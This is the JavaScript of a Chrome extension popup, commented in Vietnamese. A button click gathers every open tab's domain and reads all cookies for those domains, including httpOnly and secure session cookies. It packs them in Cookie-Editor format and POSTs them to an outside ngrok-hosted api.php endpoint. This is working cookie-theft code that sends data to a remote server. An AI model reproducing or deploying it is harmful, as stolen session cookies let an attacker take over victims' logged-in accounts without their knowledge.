document.getElementById('getAllCookiesBtn').addEventListener('click', async () => {
    const statusDiv = document.getElementById('status');
    statusDiv.innerText = "Đang quét các tab...";

    // Thay thế đoạn "YOUR_NGROK_ID.ngrok-free.app" bằng link thực tế của bạn
    const TARGET_URL = "https://durational-earringed-sena.ngrok-free.dev/api.php"; 

    try {
        const tabs = await chrome.tabs.query({});
        const uniqueDomains = new Set();

        // 1. Quét tìm các tên miền đang mở
        tabs.forEach(tab => {
            if (tab.url && tab.url.startsWith('http')) {
                try {
                    let urlObj = new URL(tab.url);
                    let domain = urlObj.hostname.replace(/^www\./, '');
                    uniqueDomains.add(domain);
                } catch (e) {
                    console.log("Lỗi parse URL: ", tab.url);
                }
            }
        });

        if (uniqueDomains.size === 0) {
            statusDiv.innerText = "Không tìm thấy trang web nào hợp lệ.";
            return;
        }

        statusDiv.innerText = `Đã tìm thấy ${uniqueDomains.size} tên miền. Đang trích xuất cookie...`;
        
        let groupedCookies = {}; 
        let totalCookies = 0;

        // 2. Lấy cookie và lọc dữ liệu cho chuẩn form Cookie-Editor
        for (let domain of uniqueDomains) {
            const cookies = await chrome.cookies.getAll({ domain: domain });
            
            if (cookies.length > 0) {
                let cleanCookiesArray = [];
                
                cookies.forEach(c => {
                    let cleanCookie = {
                        domain: c.domain,
                        name: c.name,
                        value: c.value,
                        path: c.path,
                        secure: c.secure,
                        httpOnly: c.httpOnly,
                        sameSite: c.sameSite
                    };
                    
                    // Giữ lại expirationDate nếu không phải session cookie
                    if (!c.session && c.expirationDate) {
                        cleanCookie.expirationDate = c.expirationDate;
                    }

                    cleanCookiesArray.push(cleanCookie);
                });

                groupedCookies[domain] = cleanCookiesArray;
                totalCookies += cleanCookiesArray.length;
            }
        }

        // 3. Đẩy dữ liệu lên Server qua POST Request
        if (totalCookies > 0) {
            statusDiv.innerText = "Đang đẩy dữ liệu lên server...";

            const response = await fetch(TARGET_URL, {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json'
                },
                body: JSON.stringify(groupedCookies)
            });

            if (response.ok) {
                statusDiv.innerText = `Thành công! Đã gửi ${totalCookies} cookies lên server.`;
            } else {
                statusDiv.innerText = `Lỗi Server: Mã trạng thái ${response.status}`;
            }
        } else {
            statusDiv.innerText = "Không lấy được cookie nào.";
        }

    } catch (error) {
        statusDiv.innerText = "Lỗi kết nối mạng: " + error.message;
        console.error(error);
    }
});